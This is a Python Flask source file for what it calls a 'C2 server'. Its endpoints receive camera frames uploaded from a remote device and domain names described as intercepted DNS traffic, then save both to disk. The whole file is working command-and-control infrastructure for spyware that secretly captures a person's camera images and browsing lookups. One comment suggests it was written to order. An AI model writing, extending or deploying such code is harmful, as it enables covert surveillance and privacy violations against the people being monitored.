import os
import cv2
import numpy as np
from flask import Flask, request
from datetime import datetime

app = Flask(__name__)

# Directory setup
SAVE_DIR = "captured_data"
FRAME_DIR = os.path.join(SAVE_DIR, "frames")
DNS_LOG_FILE = os.path.join(SAVE_DIR, "dns_history.txt")

for d in [SAVE_DIR, FRAME_DIR]:
    if not os.path.exists(d):
        os.makedirs(d)

frame_count = 0

@app.route('/upload', methods=['POST'])
def upload():
    global frame_count
    try:
        frame_data = np.frombuffer(request.data, dtype=np.uint8)
        img = cv2.imdecode(frame_data, cv2.IMREAD_COLOR)
        if img is not None:
            img = cv2.rotate(img, cv2.ROTATE_90_CLOCKWISE)
            cv2.imwrite(os.path.join(FRAME_DIR, f"frame_{frame_count}.jpg"), img)
            print(f"[{datetime.now().strftime('%H:%M:%S')}] Frame {frame_count} saved.")
            frame_count += 1
        return "OK", 200
    except Exception as e:
        return str(e), 500

@app.route('/dns_log', methods=['POST'])
@app.route('/dns_log', methods=['POST'])
def dns_log():
    try:
        # request.get_data(as_text=True) is safer for reading raw strings
        domain = request.get_data(as_text=True).strip()
        
        if domain:
            timestamp = datetime.now().strftime('%H:%M:%S')
            log_msg = f"[{timestamp}] EAVESDROPPING ON INTERCEPTED DNS: {domain}"
            
            # Print to terminal in RED (with flush=True to force it to show up)
            print(f"\033[1;31m{log_msg}\033[0m", flush=True)
            
            # Save to history file
            with open(DNS_LOG_FILE, "a") as f:
                f.write(log_msg + "\n")
        else:
            # THIS IS THE ELSE LOGIC YOU ASKED FOR
            print(f"[{datetime.now().strftime('%H:%M:%S')}] RECEIVED EMPTY DNS PACKET", flush=True)
                
        return "OK", 200
    except Exception as e:
        print(f"Logging error: {e}")
        return "Error", 500
if __name__ == '__main__':
    print("\n" + "="*40)
    print("SEC-ANALYZE C2 SERVER ACTIVE")
    print("="*40 + "\n")
    app.run(host='0.0.0.0', port=5000, threaded=True)